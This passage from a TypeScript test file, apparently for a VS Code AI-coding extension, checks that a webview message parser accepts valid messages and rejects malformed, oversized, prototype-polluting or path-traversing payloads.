  it('allows only POST without query parameters for citation symbol checks', () => {
    for (const [method, path, allowed] of [
      ['POST', '/varro/citation-symbols', true],
      ['GET', '/varro/citation-symbols', false],
      ['POST', '/varro/citation-symbols?directory=/other', false],
    ] as const) {
      const parsed = parseWebviewMessage({
        type: 'api/request',
        payload: {
          id: 1,
          method,
          path,
          body: { symbols: ['loss_weights()'] },
        },
      });
      expect(parsed !== null).toBe(allowed);
    }
  });

  it('validates permission automation lease metadata on API requests', () => {
    expect(
      parseWebviewMessage({
        type: 'api/request',
        payload: {
          id: 1,
          method: 'POST',
          path: '/permission/perm-1/reply',
          permissionAutomationLease: 4,
          permissionAutomationSessionID: 'session-1',
        },
      })
    ).toEqual({
      type: 'api/request',
      payload: {
        id: 1,
        method: 'POST',
        path: '/permission/perm-1/reply',
        permissionAutomationLease: 4,
        permissionAutomationSessionID: 'session-1',
      },
    });
    expect(
      parseWebviewMessage({
        type: 'api/request',
        payload: {
          id: 1,
          method: 'POST',
          path: '/permission/perm-1/reply',
          permissionAutomationLease: -1,
        },
      })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'api/request',
        payload: {
          id: 1,
          method: 'POST',
          path: '/permission/perm-1/reply',
          permissionAutomationSessionID: 'session-1',
        },
      })
    ).toBeNull();
    for (const sessionID of ['', '__proto__', 'x'.repeat(513)]) {
      expect(
        parseWebviewMessage({
          type: 'api/request',
          payload: {
            id: 1,
            method: 'POST',
            path: '/permission/perm-1/reply',
            permissionAutomationLease: 4,
            permissionAutomationSessionID: sessionID,
          },
        })
      ).toBeNull();
    }
  });

  it('validates API cancellation keys', () => {
    expect(
      parseWebviewMessage({
        type: 'api/request',
        payload: { id: 1, cancelKey: 'request-token', method: 'GET', path: '/session' },
      })
    ).toEqual({
      type: 'api/request',
      payload: { id: 1, cancelKey: 'request-token', method: 'GET', path: '/session' },
    });
    expect(
      parseWebviewMessage({
        type: 'api/cancel',
        payload: { id: 1, cancelKey: 'request-token' },
      })
    ).toEqual({ type: 'api/cancel', payload: { id: 1, cancelKey: 'request-token' } });
    expect(
      parseWebviewMessage({ type: 'api/cancel', payload: { id: 1, cancelKey: '' } })
    ).toBeNull();
  });

  it('sanitizes bounded JSON-compatible API request bodies', () => {
    const body = {
      parts: [{ type: 'text', text: 'Implement the next item' }],
      model: { providerID: 'openai', modelID: 'gpt-5' },
      noReply: false,
      metadata: null,
      variant: undefined,
    };

    const parsed = parseWebviewMessage({
      type: 'api/request',
      payload: { id: 1, method: 'POST', path: '/session/session-1/prompt_async', body },
    });

    expect(parsed).toEqual({
      type: 'api/request',
      payload: { id: 1, method: 'POST', path: '/session/session-1/prompt_async', body },
    });
    if (parsed?.type === 'api/request') {
      expect(parsed.payload.body).not.toBe(body);
      expect(Object.hasOwn(parsed.payload.body as object, 'variant')).toBe(false);
    }
  });

  it('accepts only the true interrupted recovery marker', () => {
    expect(
      parseWebviewMessage({
        type: 'api/request',
        payload: {
          id: 1,
          method: 'POST',
          path: '/session/session-1/prompt_async',
          interruptedRecovery: true,
          body: { parts: [] },
        },
      })
    ).toEqual({
      type: 'api/request',
      payload: {
        id: 1,
        method: 'POST',
        path: '/session/session-1/prompt_async',
        interruptedRecovery: true,
        body: { parts: [] },
      },
    });
    expect(
      parseWebviewMessage({
        type: 'api/request',
        payload: {
          id: 2,
          method: 'POST',
          path: '/session/session-1/prompt_async',
          interruptedRecovery: false,
        },
      })
    ).toBeNull();
  });

  it('accepts only structurally valid native PDF prompt and queue payloads', () => {
    const pdf = {
      id: 'pdf-1',
      url: 'data:application/pdf;base64,JVBERi0xCg==',
      mime: 'application/pdf',
      filename: 'spec.pdf',
      size: 7,
    };
    expect(
      parseWebviewMessage({
        type: 'api/request',
        payload: {
          id: 1,
          method: 'POST',
          path: '/session/session-1/prompt_async',
          body: { parts: [{ type: 'file', mime: pdf.mime, filename: pdf.filename, url: pdf.url }] },
        },
      })
    ).not.toBeNull();
    expect(
      parseWebviewMessage({
        type: 'queued-messages/update',
        payload: {
          messages: [
            {
              id: 'queue-1',
              sessionId: 'session-1',
              text: '',
              droppedFiles: [],
              clipboardImages: [],
              nativePdfs: [pdf],
              terminalSelection: null,
            },
          ],
        },
      })
    ).not.toBeNull();
    expect(
      parseWebviewMessage({
        type: 'api/request',
        payload: {
          id: 2,
          method: 'POST',
          path: '/session/session-1/prompt_async',
          body: {
            parts: [
              {
                type: 'file',
                mime: 'application/pdf',
                filename: 'fake.pdf',
                url: 'data:application/pdf;base64,bm90IGEgcGRm',
              },
            ],
          },
        },
      })
    ).toBeNull();
  });

  it('rejects malformed queued message routing records atomically', () => {
    const valid = {
      id: 'queue-1',
      messageId: 'message-1',
      sessionId: 'session-1',
      text: '',
      agent: 'build',
      paused: false,
      droppedFiles: [],
      clipboardImages: [],
      terminalSelection: null,
    };
    expect(parseQueuedMessageUpdate([valid])).not.toBeNull();
    expect(parseQueuedMessageUpdate([valid, {}])).toBeNull();
    for (const field of ['id', 'sessionId', 'text'] as const) {
      const malformed: Partial<typeof valid> = { ...valid };
      delete malformed[field];
      expect(parseQueuedMessageUpdate([malformed])).toBeNull();
    }
    for (const unsafe of ['__proto__', 'constructor', 'prototype', 'x'.repeat(513)]) {
      expect(parseQueuedMessageUpdate([{ ...valid, id: unsafe }])).toBeNull();
      expect(parseQueuedMessageUpdate([{ ...valid, sessionId: unsafe }])).toBeNull();
      expect(parseQueuedMessageUpdate([{ ...valid, messageId: unsafe }])).toBeNull();
      expect(parseQueuedMessageUpdate([{ ...valid, ownerViewId: unsafe }])).toBeNull();
    }
    expect(parseQueuedMessageUpdate([{ ...valid, agent: 'x'.repeat(513) }])).toBeNull();
    expect(parseQueuedMessageUpdate([{ ...valid, paused: 'false' }])).toBeNull();
    expect(
      parseQueuedMessageUpdate([{ ...valid, followupTitle: 'Inspect parser failures' }])
    ).not.toBeNull();
    for (const followupTitle of ['', 'x'.repeat(49), 123, 'one\ntwo']) {
      expect(parseQueuedMessageUpdate([{ ...valid, followupTitle }])).toBeNull();
    }
    expect(
      parseQueuedMessageUpdate([{ ...valid, queuedContext: { visionDelegationAvailable: 'yes' } }])
    ).toBeNull();
    expect(
      parseQueuedMessageUpdate([{ ...valid, text: 'x'.repeat(8 * 1024 * 1024 + 1) }])
    ).toBeNull();
  });

  it('preserves multiple image-heavy queue items without consuming the JSON text budget', () => {
    const size = 5 * 1024 * 1024;
    const image = {
      id: 'image-1',
      mime: 'image/png',
      filename: 'image.png',
      size,
      url: `data:image/png;base64,${Buffer.alloc(size).toString('base64')}`,
    };
    const messages = ['queue-1', 'queue-2'].map((id) => ({
      id,
      sessionId: 'session-1',
      text: 'Review these images',
      droppedFiles: [],
      clipboardImages: Array.from({ length: 5 }, (_, index) => ({
        ...image,
        id: `image-${index}`,
      })),
      terminalSelection: null,
    }));
    const parsed = parseQueuedMessageUpdate(messages);
    expect(parsed?.type).toBe('queued-messages/update');
    if (parsed?.type !== 'queued-messages/update') throw new Error('Queue update rejected');
    expect(parsed.payload.messages).toMatchObject(messages);
    expect(
      parseQueuedMessageUpdate([{ ...messages[0], text: 'x'.repeat(8 * 1024 * 1024 + 1) }])
    ).toBeNull();
    expect(
      parseQueuedMessageUpdate([
        { ...messages[0], clipboardImages: [{ ...image, size: size + 1 }] },
      ])
    ).toBeNull();
    expect(
      parseQueuedMessageUpdate([
        { ...messages[0], clipboardImages: Array.from({ length: 6 }, () => ({ ...image })) },
      ])
    ).toBeNull();
    expect(
      parseQueuedMessageUpdate([
        { ...messages[0], clipboardImages: [{ ...image, url: 'data:image/png;base64,AAAA' }] },
      ])
    ).toBeNull();
  });

  it('validates manual queued-message dispatch claims', () => {
    const claim = {
      type: 'queued-messages/claim',
      payload: {
        requestId: 1,
        itemId: 'queue-1',
        sessionId: 'session-1',
        mode: 'steer',
      },
    } as const;

    expect(parseWebviewMessage(claim)).toEqual(claim);
    expect(
      parseWebviewMessage({ ...claim, payload: { ...claim.payload, mode: 'invalid' } })
    ).toBeNull();
  });

  it('validates session permission mode updates', () => {
    expect(
      parseWebviewMessage({
        type: 'permission-mode/update',
        payload: { sessionId: 'session-1', mode: 'full' },
      })
    ).toEqual({
      type: 'permission-mode/update',
      payload: { sessionId: 'session-1', mode: 'full' },
    });
    expect(
      parseWebviewMessage({
        type: 'permission-mode/update',
        payload: { sessionId: 'session-1', mode: 'edits' },
      })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'permission-mode/update',
        payload: { sessionId: 'session-1', mode: 'invalid' },
      })
    ).toBeNull();
  });

  it('parses legacy permission mode migrations', () => {
    expect(
      parseWebviewMessage({
        type: 'permission-modes/migrate',
        payload: { modes: { 'session-1': 'auto' } },
      })
    ).toEqual({
      type: 'permission-modes/migrate',
      payload: { modes: { 'session-1': 'auto' } },
    });
  });

  it.each(['__proto__', 'constructor', 'prototype', 'x'.repeat(513)])(
    'rejects unsafe persisted session ID %s',
    (sessionId) => {
      const model = { providerID: 'openai', modelID: 'gpt-5.6-sol' };
      expect(
        parseWebviewMessage({
          type: 'permission-mode/update',
          payload: { sessionId, mode: 'full' },
        })
      ).toBeNull();
      expect(
        parseWebviewMessage({
          type: 'permission-modes/migrate',
          payload: { modes: { [sessionId]: 'auto' } },
        })
      ).toBeNull();
      expect(
        parseWebviewMessage({
          type: 'session-model/update',
          payload: { sessionId, model },
        })
      ).toBeNull();
      expect(
        parseWebviewMessage({
          type: 'session-models/migrate',
          payload: { models: { [sessionId]: model } },
        })
      ).toBeNull();
    }
  );

  it('validates session model updates with reasoning variants', () => {
    expect(
      parseWebviewMessage({
        type: 'session-model/update',
        payload: {
          sessionId: 'session-1',
          model: { providerID: 'openai', modelID: 'gpt-5.6-sol', variant: 'xhigh' },
        },
      })
    ).toEqual({
      type: 'session-model/update',
      payload: {
        sessionId: 'session-1',
        model: { providerID: 'openai', modelID: 'gpt-5.6-sol', variant: 'xhigh' },
      },
    });
    expect(
      parseWebviewMessage({
        type: 'session-model/update',
        payload: { sessionId: 'session-1', model: { providerID: 'openai', modelID: 1 } },
      })
    ).toBeNull();
  });

  it('preserves a session model variant when opening an editor', () => {
    expect(
      parseWebviewMessage({
        type: 'session/open-in-editor',
        payload: {
          sessionId: 'session-1',
          title: 'Session 1',
          model: { providerID: 'openai', modelID: 'gpt-5.6-sol', variant: 'xhigh' },
        },
      })
    ).toEqual({
      type: 'session/open-in-editor',
      payload: {
        sessionId: 'session-1',
        title: 'Session 1',
        model: { providerID: 'openai', modelID: 'gpt-5.6-sol', variant: 'xhigh' },
      },
    });
  });

  it('rejects unsafe or structurally excessive API request bodies', () => {
    const cyclic: Record<string, unknown> = {};
    cyclic.self = cyclic;
    const deep: Record<string, unknown> = {};
    let cursor = deep;
    for (let index = 0; index < 30; index += 1) {
      const next: Record<string, unknown> = {};
      cursor.next = next;
      cursor = next;
    }
    const tooLongString = 'x'.repeat(8 * 1024 * 1024 + 1);

    const invalidBodies: unknown[] = [
      cyclic,
      deep,
      { value: () => true },
      { value: Symbol('nope') },
      { value: 1n },
      { value: Number.NaN },
      Array.from({ length: 5_001 }, () => null),
      Array.from({ length: 4_500 }, () => ({ first: 1, second: 2 })),
      { value: tooLongString },
      Object.defineProperty({}, 'hidden', { value: true }),
      { [Symbol('key')]: true },
    ];

    for (const body of invalidBodies) {
      expect(
        parseWebviewMessage({
          type: 'api/request',
          payload: { id: 1, method: 'POST', path: '/session', body },
        })
      ).toBeNull();
    }
  });

  it('accepts a request to open filtered VS Code settings', () => {
    expect(
      parseWebviewMessage({
        type: 'vscode/open-settings',
        payload: { query: 'Varro' },
      })
    ).toEqual({ type: 'vscode/open-settings', payload: { query: 'Varro' } });

    expect(parseWebviewMessage({ type: 'vscode/open-settings', payload: {} })).toEqual({
      type: 'vscode/open-settings',
      payload: {},
    });
  });

  it('accepts providers/refresh without payload', () => {
    expect(parseWebviewMessage({ type: 'providers/refresh' })).toEqual({
      type: 'providers/refresh',
    });
    expect(parseWebviewMessage({ type: 'vscode/show-output' })).toEqual({
      type: 'vscode/show-output',
    });

    expect(
      parseWebviewMessage({ type: 'vscode/mermaid-preview', payload: { open: true } })
    ).toEqual({ type: 'vscode/mermaid-preview', payload: { open: true } });
    expect(
      parseWebviewMessage({ type: 'vscode/mermaid-preview', payload: { open: 'yes' } })
    ).toBeNull();
  });

  it('accepts embedded provider auth changes', () => {
    expect(parseWebviewMessage({ type: 'providers/auth-changed' })).toEqual({
      type: 'providers/auth-changed',
    });
    expect(parseWebviewMessage({ type: 'providers/reauthenticated' })).toBeNull();
  });

  it('accepts providers/watch with active state', () => {
    expect(parseWebviewMessage({ type: 'providers/watch', payload: { active: true } })).toEqual({
      type: 'providers/watch',
      payload: { active: true },
    });
  });

  it('accepts bounded permission reveal IDs', () => {
    expect(
      parseWebviewMessage({
        type: 'permission/reveal',
        payload: { permissionId: 'perm-1' },
      })
    ).toEqual({ type: 'permission/reveal', payload: { permissionId: 'perm-1' } });
    expect(
      parseWebviewMessage({ type: 'permission/reveal', payload: { permissionId: '' } })
    ).toBeNull();
  });

  it('accepts session export messages with a valid session id', () => {
    expect(
      parseWebviewMessage({ type: 'session/export', payload: { sessionId: 'session-1' } })
    ).toEqual({
      type: 'session/export',
      payload: { sessionId: 'session-1' },
    });

    expect(parseWebviewMessage({ type: 'session/export', payload: {} })).toBeNull();
  });

  it('accepts usage report requests', () => {
    expect(
      parseWebviewMessage({ type: 'usage/report', payload: { includeAllTime: true } })
    ).toEqual({ type: 'usage/report', payload: { includeAllTime: true } });
    expect(parseWebviewMessage({ type: 'usage/report' })).toBeNull();
  });

  it('accepts session usage report requests', () => {
    expect(
      parseWebviewMessage({
        type: 'usage/session-report',
        payload: { sessionId: 'session-1', directory: '/repo' },
      })
    ).toEqual({
      type: 'usage/session-report',
      payload: { sessionId: 'session-1', directory: '/repo' },
    });
    expect(parseWebviewMessage({ type: 'usage/session-report', payload: {} })).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'usage/session-report',
        payload: { sessionId: 'session-1', directory: 7 },
      })
    ).toBeNull();
  });

  it('parses every Ralph command and reconstructs nested legacy runs', () => {
    const config = createRalphConfig();
    const run = createRalphRun();

    expect(
      parseWebviewMessage({ type: 'ralph/start', payload: { config, ignored: true } })
    ).toEqual({ type: 'ralph/start', payload: { config } });

    for (const type of ['ralph/stop', 'ralph/pause', 'ralph/resume'] as const) {
      expect(parseWebviewMessage({ type, payload: { managerSessionId: 'manager-1' } })).toEqual({
        type,
        payload: { managerSessionId: 'manager-1' },
      });
    }

    expect(
      parseWebviewMessage({
        type: 'ralph/update-model',
        payload: {
          managerSessionId: 'manager-1',
          model: { providerID: 'anthropic', modelID: 'claude', variant: 'max' },
        },
      })
    ).toEqual({
      type: 'ralph/update-model',
      payload: {
        managerSessionId: 'manager-1',
        model: { providerID: 'anthropic', modelID: 'claude', variant: 'max' },
      },
    });
    expect(
      parseWebviewMessage({
        type: 'ralph/update-model',
        payload: { managerSessionId: 'manager-1', model: null },
      })
    ).toEqual({
      type: 'ralph/update-model',
      payload: { managerSessionId: 'manager-1', model: null },
    });

    expect(
      parseWebviewMessage({
        type: 'ralph/sync',
        payload: { legacyRuns: { 'manager-1': run } },
      })
    ).toEqual({
      type: 'ralph/sync',
      payload: { legacyRuns: { 'manager-1': run } },
    });
    expect(parseWebviewMessage({ type: 'ralph/sync', payload: {} })).toEqual({
      type: 'ralph/sync',
      payload: {},
    });
  });

  it('rejects malformed or unbounded Ralph command payloads', () => {
    const { workspaceDirectory: _workspaceDirectory, ...legacyConfig } = createRalphConfig();
    expect(
      parseWebviewMessage({ type: 'ralph/start', payload: { config: legacyConfig } })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'ralph/sync',
        payload: {
          legacyRuns: {
            'manager-1': {
              ...createRalphRun(),
              config: legacyConfig,
            },
          },
        },
      })
    ).toEqual({
      type: 'ralph/sync',
      payload: {
        legacyRuns: {
          'manager-1': {
            ...createRalphRun(),
            config: { ...legacyConfig, workspaceDirectory: null },
          },
        },
      },
    });
    expect(
      parseWebviewMessage({
        type: 'ralph/start',
        payload: { config: { ...createRalphConfig(), iterations: 1_000 } },
      })
    ).not.toBeNull();
    expect(
      parseWebviewMessage({
        type: 'ralph/start',
        payload: { config: { ...createRalphConfig(), iterations: 1_001 } },
      })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'ralph/sync',
        payload: {
          legacyRuns: {
            'manager-1': {
              ...createRalphRun(),
              iterations: [{ ...createRalphRun().iterations[0], phase: 'unknown' }],
            },
          },
        },
      })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'ralph/start',
        payload: {
          config: {
            ...createRalphConfig(),
            model: { providerID: 'openai', modelID: '' },
          },
        },
      })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'ralph/stop',
        payload: { managerSessionId: 'x'.repeat(513) },
      })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'ralph/update-model',
        payload: { managerSessionId: 'manager-1', model: {} },
      })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'ralph/sync',
        payload: {
          legacyRuns: {
            'manager-1': { ...createRalphRun(), status: 'unknown' },
          },
        },
      })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'ralph/sync',
        payload: {
          legacyRuns: Object.fromEntries(
            Array.from({ length: 101 }, (_, index) => [
              `manager-${index}`,
              {
                ...createRalphRun(),
                config: { ...createRalphConfig(), managerSessionId: `manager-${index}` },
              },
            ])
          ),
        },
      })
    ).toBeNull();
  });

  it('rejects reserved Ralph manager, legacy record, and nested session IDs', () => {
    expect(
      parseWebviewMessage({
        type: 'ralph/start',
        payload: { config: { ...createRalphConfig(), managerSessionId: 'constructor' } },
      })
    ).toBeNull();

    for (const type of ['ralph/stop', 'ralph/pause', 'ralph/resume'] as const) {
      expect(parseWebviewMessage({ type, payload: { managerSessionId: 'prototype' } })).toBeNull();
    }
    expect(
      parseWebviewMessage({
        type: 'ralph/update-model',
        payload: { managerSessionId: '__proto__', model: null },
      })
    ).toBeNull();

    const reservedRun = {
      ...createRalphRun(),
      config: { ...createRalphConfig(), managerSessionId: '__proto__' },
    };
    const legacyRuns = JSON.parse(`{"__proto__":${JSON.stringify(reservedRun)}}`) as Record<
      string,
      unknown
    >;
    expect(parseWebviewMessage({ type: 'ralph/sync', payload: { legacyRuns } })).toBeNull();

    expect(
      parseWebviewMessage({
        type: 'ralph/sync',
        payload: {
          legacyRuns: {
            'manager-1': {
              ...createRalphRun(),
              iterations: [{ ...createRalphRun().iterations[0], childSessionId: 'constructor' }],
            },
          },
        },
      })
    ).toBeNull();
  });

  it('enforces cumulative Ralph string, node, and path-entry budgets', () => {
    const sharedPrompt = 'x'.repeat(90_000);
    const stringHeavyRuns = Object.fromEntries(
      Array.from({ length: 100 }, (_, index) => {
        const managerSessionId = `manager-${index}`;
        return [
          managerSessionId,
          {
            config: {
              ...createRalphConfig(),
              managerSessionId,
              promptTemplate: sharedPrompt,
            },
            status: 'paused',
            currentIteration: 0,
            iterations: [],
            updatedAt: 100,
          },
        ];
      })
    );
    expect(
      parseWebviewMessage({
        type: 'ralph/sync',
        payload: { legacyRuns: stringHeavyRuns },
      })
    ).toBeNull();

    expect(
      parseWebviewMessage({
        type: 'ralph/start',
        payload: {
          config: {
            ...createRalphConfig(),
            ignored: Array.from({ length: 100_001 }, () => null),
          },
        },
      })
    ).toBeNull();

    const filesChanged = Array.from({ length: 21 }, (_, index) => `src/file-${index}.ts`);
    const pathHeavyRun = {
      ...createRalphRun(),
      config: { ...createRalphConfig(), iterations: 1_000 },
      currentIteration: 1_000,
      iterations: Array.from({ length: 1_000 }, (_, index) => ({
        index: index + 1,
        childSessionId: `child-${index}`,
        status: 'passed',
        startedAt: 100 + index,
        endedAt: 101 + index,
        filesChanged,
        verification: {},
      })),
    };
    expect(
      parseWebviewMessage({
        type: 'ralph/sync',
        payload: { legacyRuns: { 'manager-1': pathHeavyRun } },
      })
    ).toBeNull();
  });

  it('rejects malformed payloads for typed messages', () => {
    expect(parseWebviewMessage({ type: 'webview/focus', payload: { focused: 'yes' } })).toBeNull();
    expect(parseWebviewMessage({ type: 'providers/watch', payload: { active: 'yes' } })).toBeNull();

    expect(
      parseWebviewMessage({
        type: 'files/search',
        payload: { requestId: 1.5, query: 'src', limit: -1 },
      })
    ).toBeNull();

    expect(
      parseWebviewMessage({
        type: 'files/drop-content',
        payload: {
          files: [{ name: 'note.txt', content: 'Zm9v', size: 10 * 1024 * 1024 + 1 }],
        },
      })
    ).toBeNull();

    expect(
      parseWebviewMessage({
        type: 'config/update',
        payload: {
          desktopSessionPaneSide: 'bottom',
          defaultPermissionMode: 'full',
        },
      })
    ).toBeNull();

    expect(
      parseWebviewMessage({ type: 'log', payload: { msg: 'hello', level: 'debug' } })
    ).toBeNull();
  });

  it.each([undefined, null, '1', -1, 1.5, NaN, Infinity, -Infinity, Number.MAX_SAFE_INTEGER + 1])(
    'rejects invalid workspace selection requestId %s',
    (requestId) => {
      expect(
        parseWebviewMessage({ type: 'workspace/select', payload: { path: '/repo', requestId } })
      ).toBeNull();
    }
  );

  it.each([0, 1, Number.MAX_SAFE_INTEGER])(
    'accepts workspace selection requestId %s',
    (requestId) => {
      const message = { type: 'workspace/select', payload: { path: '/repo', requestId } };
      expect(parseWebviewMessage(message)).toEqual(message);
    }
  );

  it.each([undefined, null, '', 1, 'a'.repeat(16_385)])(
    'rejects invalid workspace selection paths',
    (path) => {
      expect(
        parseWebviewMessage({ type: 'workspace/select', payload: { path, requestId: 0 } })
      ).toBeNull();
    }
  );

  it('validates workspace selection, command state, and session diff identity', () => {
    expect(parseWebviewMessage({ type: 'vscode/open-folder' })).toEqual({
      type: 'vscode/open-folder',
    });
    expect(parseWebviewMessage({ type: 'webview/reload' })).toEqual({
      type: 'webview/reload',
    });
    expect(
      parseWebviewMessage({
        type: 'workspace/select',
        payload: { path: '/repo/packages/app', requestId: 7 },
      })
    ).toEqual({ type: 'workspace/select', payload: { path: '/repo/packages/app', requestId: 7 } });
    expect(
      parseWebviewMessage({
        type: 'commands/state',
        payload: {
          canAbort: true,
          canSwitchSessions: false,
          model: { providerID: 'openai', modelID: 'gpt-5.6-sol', variant: 'high' },
        },
      })
    ).toEqual({
      type: 'commands/state',
      payload: {
        canAbort: true,
        canSwitchSessions: false,
        model: { providerID: 'openai', modelID: 'gpt-5.6-sol', variant: 'high' },
      },
    });
    expect(
      parseWebviewMessage({
        type: 'commands/state',
        payload: { canAbort: false, canSwitchSessions: true, model: null },
      })
    ).toEqual({
      type: 'commands/state',
      payload: { canAbort: false, canSwitchSessions: true, model: null },
    });
    expect(
      parseWebviewMessage({
        type: 'commands/state',
        payload: {
          canAbort: false,
          canSwitchSessions: true,
          canNavigateBack: true,
          canNavigateForward: false,
          model: null,
        },
      })
    ).toEqual({
      type: 'commands/state',
      payload: {
        canAbort: false,
        canSwitchSessions: true,
        canNavigateBack: true,
        canNavigateForward: false,
        model: null,
      },
    });
    expect(
      parseWebviewMessage({
        type: 'commands/state',
        payload: { canAbort: false, canSwitchSessions: true, canNavigateBack: 1, model: null },
      })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'vscode/open',
        payload: { path: 'src/app.ts', view: 'diff', sessionID: 'session-1' },
      })
    ).toEqual({
      type: 'vscode/open',
      payload: { path: 'src/app.ts', view: 'diff', sessionID: 'session-1' },
    });
    expect(
      parseWebviewMessage({
        type: 'commands/state',
        payload: { canAbort: 'yes', canSwitchSessions: false, model: null },
      })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'commands/state',
        payload: { canAbort: false, canSwitchSessions: false, model: { providerID: 'openai' } },
      })
    ).toBeNull();
  });

  it('validates session-scoped folder openings and read-only location metadata routes', () => {
    expect(isAllowedApiRequest('GET', '/varro/session/ses_other/reference')).toBe(true);
    expect(isAllowedApiRequest('POST', '/varro/session/ses_other/reference')).toBe(true);
    expect(isAllowedApiRequest('PATCH', '/varro/session/ses_other/reference')).toBe(false);
    expect(
      isAllowedApiRequest('GET', '/varro/session/ses_other/reference?directory=%2Fother')
    ).toBe(false);
    const message = {
      type: 'vscode/open-folder',
      payload: { sessionId: 'session-1', directory: '/repo' },
    };
    expect(parseWebviewMessage(message)).toEqual(message);
    for (const payload of [
      null,
      {},
      { sessionId: '../foreign', directory: '/repo' },
      { sessionId: 'session-1' },
      { sessionId: 'session-1', directory: 42 },
    ])
      expect(parseWebviewMessage({ type: 'vscode/open-folder', payload })).toBeNull();
    expect(isAllowedApiRequest('GET', '/varro/session/session-1/location?directory=%2Frepo')).toBe(
      true
    );
    expect(isAllowedApiRequest('POST', '/varro/session/session-1/location')).toBe(false);
    expect(isAllowedApiRequest('GET', '/varro/session/session-1/location?extra=1')).toBe(false);
  });

  it('validates and preserves selected-model visibility in command state', () => {
    for (const model of [null, { providerID: 'openai', modelID: 'gpt' }]) {
      for (const modelVisible of [false, true]) {
        const message = {
          type: 'commands/state',
          payload: { canAbort: false, canSwitchSessions: false, model, modelVisible },
        };
        expect(parseWebviewMessage(message)).toEqual(message);
      }
      expect(
        parseWebviewMessage({
          type: 'commands/state',
          payload: { canAbort: false, canSwitchSessions: false, model, modelVisible: 'yes' },
        })
      ).toBeNull();
    }
  });

  it('validates editor panel actions and routes', () => {
    expect(parseWebviewMessage({ type: 'chat/new-editor' })).toEqual({ type: 'chat/new-editor' });
    expect(
      parseWebviewMessage({
        type: 'session/open-in-editor',
        payload: { sessionId: 'session-1', title: 'Editor session' },
      })
    ).toEqual({
      type: 'session/open-in-editor',
      payload: { sessionId: 'session-1', title: 'Editor session' },
    });
    expect(
      parseWebviewMessage({
        type: 'editor/route-changed',
        payload: { route: { type: 'session', sessionId: 'session-2', title: 'Updated title' } },
      })
    ).toEqual({
      type: 'editor/route-changed',
      payload: { route: { type: 'session', sessionId: 'session-2', title: 'Updated title' } },
    });
    expect(
      parseWebviewMessage({
        type: 'editor/route-changed',
        payload: { route: { type: 'session', sessionId: '../foreign' } },
      })
    ).toBeNull();
  });

  it('preserves a Markdown heading separately from the file path', () => {
    const message = {
      type: 'vscode/open',
      payload: { path: '/repo/report #1.md', fragment: 'example-project', exact: true },
    };
    expect(parseWebviewMessage(message)).toEqual(message);
  });

  it.each([
    { path: 'report.pdf', fragment: 'example' },
    { path: 'report.md', fragment: 123 },
    { path: 'report.md', fragment: 'a'.repeat(4097) },
    { path: 'report.md', fragment: 'example', line: 10 },
  ])('rejects invalid file heading requests: %#', (payload) => {
    expect(parseWebviewMessage({ type: 'vscode/open', payload })).toBeNull();
  });

  it('preserves file-reference ranges and session scope', () => {
    const message = {
      type: 'vscode/open',
      payload: {
        path: 'models/file.py',
        line: 710,
        endLine: 744,
        sessionID: 'nested-session',
        directory: '/repo/packages/app',
      },
    };
    expect(parseWebviewMessage(message)).toEqual(message);
  });

  it.each([
    { endLine: 10 },
    { line: 0, endLine: 10 },
    { line: 10, endLine: 9 },
    { line: 10, endLine: 10.5 },
    { line: 10, endLine: '20' },
    { line: 10, endLine: Number.MAX_SAFE_INTEGER + 1 },
  ])('rejects invalid file-reference range %j', (range) => {
    expect(
      parseWebviewMessage({ type: 'vscode/open', payload: { path: 'file.py', ...range } })
    ).toBeNull();
  });

  it('preserves the exact session directory for native diff requests', () => {
    expect(
      parseWebviewMessage({
        type: 'vscode/open',
        payload: {
          path: 'src/app.ts',
          view: 'diff',
          sessionID: 'nested-session',
          directory: '/repo/packages/app',
        },
      })
    ).toEqual({
      type: 'vscode/open',
      payload: {
        path: 'src/app.ts',
        view: 'diff',
        sessionID: 'nested-session',
        directory: '/repo/packages/app',
      },
    });
  });

  it('validates dropped-content encoding, declared sizes, and aggregate limits', () => {
    expect(
      parseWebviewMessage({
        type: 'files/drop-content',
        payload: { files: [{ name: 'note.txt', content: 'aGVsbG8=', size: 5 }] },
      })
    ).toEqual({
      type: 'files/drop-content',
      payload: { files: [{ name: 'note.txt', content: 'aGVsbG8=', size: 5 }] },
    });

    expect(
      parseWebviewMessage({
        type: 'files/drop-content',
        payload: { files: [{ name: 'note.txt', content: 'aGVsbG8=', size: 4 }] },
      })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'files/drop-content',
        payload: { files: [{ name: 'note.txt', content: '!!!!', size: 3 }] },
      })
    ).toBeNull();

    const threeMiB = Buffer.alloc(3 * 1024 * 1024).toString('base64');
    expect(
      parseWebviewMessage({
        type: 'files/drop-content',
        payload: {
          files: Array.from({ length: 17 }, (_, index) => ({
            name: `part-${index}.bin`,
            content: threeMiB,
            size: 3 * 1024 * 1024,
          })),
        },
      })
    ).toBeNull();
  });

  it('preserves copied folder metadata, including empty folders', () => {
    for (const files of [[], [{ name: 'nested/note.txt', content: 'QQ==', size: 1 }]]) {
      const message = {
        type: 'files/drop-content',
        payload: { files, directory: { name: 'external', directories: ['nested', 'empty'] } },
      };
      expect(parseWebviewMessage(message)).toEqual(message);
    }
  });

  it.each(['../outside', '/absolute', 'C:\\outside', 'nested/../outside'])(
    'rejects unsafe folder file and directory paths: %s',
    (path) => {
      expect(
        parseWebviewMessage({
          type: 'files/drop-content',
          payload: {
            files: [{ name: path, content: 'QQ==', size: 1 }],
            directory: { name: 'root', directories: [] },
          },
        })
      ).toBeNull();
      expect(
        parseWebviewMessage({
          type: 'files/drop-content',
          payload: { files: [], directory: { name: 'root', directories: [path] } },
        })
      ).toBeNull();
    }
  );

  it('rejects malformed and unbounded copied folder metadata', () => {
    for (const directory of [
      null,
      {},
      { name: '../outside', directories: [] },
      { name: 'root', directories: [1] },
      { name: 'root', directories: Array.from({ length: 201 }, (_, i) => `${i}`) },
    ]) {
      expect(
